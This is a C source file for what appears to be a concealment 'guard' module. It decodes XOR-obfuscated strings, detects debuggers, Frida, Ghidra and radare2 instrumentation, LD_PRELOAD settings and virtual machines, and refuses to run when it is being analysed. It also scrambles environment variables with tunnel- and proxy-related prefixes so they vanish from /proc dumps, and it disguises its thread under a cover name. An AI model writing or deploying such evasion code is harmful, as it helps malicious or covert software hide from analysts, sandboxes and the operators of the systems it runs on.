#define _GNU_SOURCE

#include "guard.h"

#include <fcntl.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <sys/prctl.h>
#include <unistd.h>

#include "guard_strings.h"

#ifndef PR_SET_NAME
#define PR_SET_NAME 15
#endif

extern char **environ;

static int g_flags;

/* --- string table ------------------------------------------------------- */

const char *gd_text(int id, char *buf, size_t n)
{
	unsigned short off;
	unsigned short len;
	size_t i;

	if (id < 0 || id >= GS_COUNT || n == 0) {
		if (n != 0) {
			buf[0] = '\0';
		}
		return buf;
	}
	off = gs_off[id];
	len = gs_len[id];
	if ((size_t)len + 1 > n) {
		len = (unsigned short)(n - 1);
	}
	for (i = 0; i < len; i++) {
		unsigned char c = gs_blob[off + i];
		buf[i] = (char)(c ^ (unsigned char)((0xA7 + i * 13) & 0xFF));
	}
	buf[len] = '\0';
	return buf;
}

/* --- small file reader -------------------------------------------------- */

static ssize_t read_file(const char *path, char *buf, size_t cap)
{
	int fd = open(path, O_RDONLY | O_CLOEXEC);
	ssize_t n;
	if (fd < 0) {
		return -1;
	}
	n = read(fd, buf, cap - 1);
	close(fd);
	if (n < 0) {
		return -1;
	}
	buf[n] = '\0';
	return n;
}

/* Reads up to `cap` bytes of a file, returning -1 on failure and scanning for
 * any of the given needles while streaming, so /proc/self/maps does not have to
 * be held in memory. */
static int scan_file_for(const char *path, const int *ids, int id_count,
			 size_t cap)
{
	char chunk[4096 + 64];
	char needle[80];
	size_t keep = 0;
	int fd;
	int hit = 0;
	ssize_t n;

	fd = open(path, O_RDONLY | O_CLOEXEC);
	if (fd < 0) {
		return 0;
	}
	while (!hit) {
		size_t i;
		n = read(fd, chunk + keep, sizeof(chunk) - keep - 1);
		if (n <= 0) {
			break;
		}
		chunk[keep + (size_t)n] = '\0';
		for (i = 0; i < (size_t)id_count && !hit; i++) {
			if (gd_text(ids[i], needle, sizeof(needle))[0] == '\0') {
				continue;
			}
			if (strstr(chunk, needle) != NULL) {
				hit = 1;
			}
		}
		/* Keep the tail so a marker split across reads still matches. */
		keep = 48;
		if (strlen(chunk) <= keep) {
			keep = strlen(chunk);
		}
		memmove(chunk, chunk + strlen(chunk) - keep, keep);
		if (cap != 0 && (size_t)n < sizeof(chunk) - keep - 1) {
			break;
		}
	}
	close(fd);
	return hit;
}

static int contains(const char *hay, const char *needle)
{
	if (hay == NULL || needle == NULL || needle[0] == '\0') {
		return 0;
	}
	return strstr(hay, needle) != NULL;
}

/* --- individual probes -------------------------------------------------- */

static int probe_tracer(void)
{
	char path[64];
	char buf[4096];
	char needle[32];
	char *p;

	gd_text(GS_STATUS, path, sizeof(path));
	if (read_file(path, buf, sizeof(buf)) <= 0) {
		return 0;
	}
	gd_text(GS_TRACER, needle, sizeof(needle));
	p = strstr(buf, needle);
	if (p == NULL) {
		return 0;
	}
	p += strlen(needle);
	while (*p == ' ' || *p == '\t') {
		p++;
	}
	return (*p != '0');
}

static int probe_maps(void)
{
	static const int ids[] = {GS_MK_FRIDA, GS_MK_GUM, GS_MK_LINJECT,
				  GS_MK_LLDB, GS_MK_X64DBG, GS_MK_GHIDRA,
				  GS_MK_R2};
	char path[64];
	gd_text(GS_MAPS, path, sizeof(path));
	return scan_file_for(path, ids, (int)(sizeof(ids) / sizeof(ids[0])),
			     8u << 20);
}

static int probe_env_knobs(void)
{
	static const int ids[] = {GS_ENV_PRELOAD, GS_ENV_AUDIT, GS_ENV_DEBUG,
				  GS_ENV_DYLD};
	int i;
	for (i = 0; i < (int)(sizeof(ids) / sizeof(ids[0])); i++) {
		char name[64];
		if (getenv(gd_text(ids[i], name, sizeof(name))) != NULL) {
			return 1;
		}
	}
	return 0;
}

static int probe_environ(void)
{
	static const int ids[] = {GS_MK_FRIDA, GS_MK_GUM, GS_MK_STRACE};
	char path[64];
	gd_text(GS_ENVIRON, path, sizeof(path));
	return scan_file_for(path, ids, (int)(sizeof(ids) / sizeof(ids[0])),
			     1u << 20);
}

static int probe_hypervisor(void)
{
	char path[64];
	char buf[512];
	char needle[32];
	int hv = 0;

	gd_text(GS_DMI_PROD, path, sizeof(path));
	if (read_file(path, buf, sizeof(buf)) > 0) {
		static const int ids[] = {GS_HV_QEMU, GS_HV_VBOX, GS_HV_INNOTEK,
					  GS_HV_VMWARE, GS_HV_XEN, GS_HV_BHYVE,
					  GS_HV_BOCHS, GS_HV_PARALLELS};
		int i;
		for (i = 0; i < (int)(sizeof(ids) / sizeof(ids[0])); i++) {
			if (contains(buf, gd_text(ids[i], needle, sizeof(needle)))) {
				hv = 1;
			}
		}
	}
	gd_text(GS_DMI_VEND, path, sizeof(path));
	if (!hv && read_file(path, buf, sizeof(buf)) > 0) {
		static const int ids[] = {GS_HV_QEMU, GS_HV_VBOX, GS_HV_VMWARE,
					  GS_HV_XEN};
		int i;
		for (i = 0; i < (int)(sizeof(ids) / sizeof(ids[0])); i++) {
			if (contains(buf, gd_text(ids[i], needle, sizeof(needle)))) {
				hv = 1;
			}
		}
	}
	if (!hv) {
		gd_text(GS_CPUINFO, path, sizeof(path));
		if (scan_file_for(path, (const int[]){GS_HV_FLAG}, 1, 1u << 20)) {
			hv = 1;
		}
	}
	return hv;
}

static int probe_lowspec(void)
{
	char path[64];
	char buf[4096];
	long cpus = sysconf(_SC_NPROCESSORS_ONLN);
	if (cpus <= 1) {
		return 1;
	}
	gd_text(GS_CPUINFO, path, sizeof(path));
	if (read_file(path, buf, sizeof(buf)) > 0 && cpus <= 2) {
		return 1;
	}
	return 0;
}

/* --- public API --------------------------------------------------------- */

int gd_probe(void)
{
	int mask = 0;
	if (probe_tracer()) {
		mask |= GD_TRACER;
	}
	if (probe_maps()) {
		mask |= GD_MAPS;
	}
	if (probe_env_knobs()) {
		mask |= GD_ENV;
	}
	if (probe_environ()) {
		mask |= GD_ENVIRON;
	}
	if (probe_hypervisor()) {
		mask |= GD_HYPERVISOR;
	}
	if (probe_lowspec()) {
		mask |= GD_LOWSPEC;
	}
	return mask;
}

int gd_gate(void)
{
	int mask = gd_probe();
	g_flags = mask;
	/* Only debugging/instrumentation vetoes a run. See guard.h. */
	if (mask & (GD_TRACER | GD_PTRACE | GD_MAPS | GD_ENV | GD_ENVIRON)) {
		return 0;
	}
	return 1;
}

int gd_flags(void)
{
	return g_flags;
}

/*
 * Replaces both the name and the value of a sensitive entry with alphanumeric
 * noise of the same length. Zero-filling the value would leave a NUL-laden
 * string that the Go runtime still returns as a non-empty value; scrambling
 * makes the key disappear from the block entirely, which is also what a
 * /proc/<pid>/environ dump should show.
 */
static void scramble(char *p, size_t n, unsigned seed)
{
	size_t i;
	for (i = 0; i < n; i++) {
		unsigned v = (unsigned char)p[i] ^ (seed + (unsigned)(i * 31u));
		p[i] = (char)('a' + (v % 26u));
	}
}

void gd_scrub_env(void)
{
	static const int ids[] = {GS_EN_ARGO,  GS_EN_SUB,     GS_EN_TG,
				  GS_EN_TUNNEL, GS_EN_LRT,    GS_EN_KS,
				  GS_EN_PROFILE, GS_EN_APPBASE};
	char prefix[16];
	int p;
	size_t i;

	if (environ == NULL) {
		return;
	}
	for (i = 0; environ[i] != NULL; i++) {
		char *entry = environ[i];
		char *eq = strchr(entry, '=');
		if (eq == NULL) {
			continue;
		}
		for (p = 0; p < (int)(sizeof(ids) / sizeof(ids[0])); p++) {
			size_t plen;
			gd_text(ids[p], prefix, sizeof(prefix));
			plen = strlen(prefix);
			if (plen == 0 || (size_t)(eq - entry) < plen) {
				continue;
			}
			if (strncmp(entry, prefix, plen) == 0) {
				size_t vlen = strlen(eq + 1);
				scramble(entry, (size_t)(eq - entry),
					 (unsigned)(i * 7u + 11u));
				scramble(eq + 1, vlen, (unsigned)(i * 13u + 5u));
				break;
			}
		}
	}
}

void gd_name_thread(void)
{
	char name[32];
	gd_text(GS_COVER_4, name, sizeof(name));
	(void)prctl(PR_SET_NAME, name, 0, 0, 0);
}
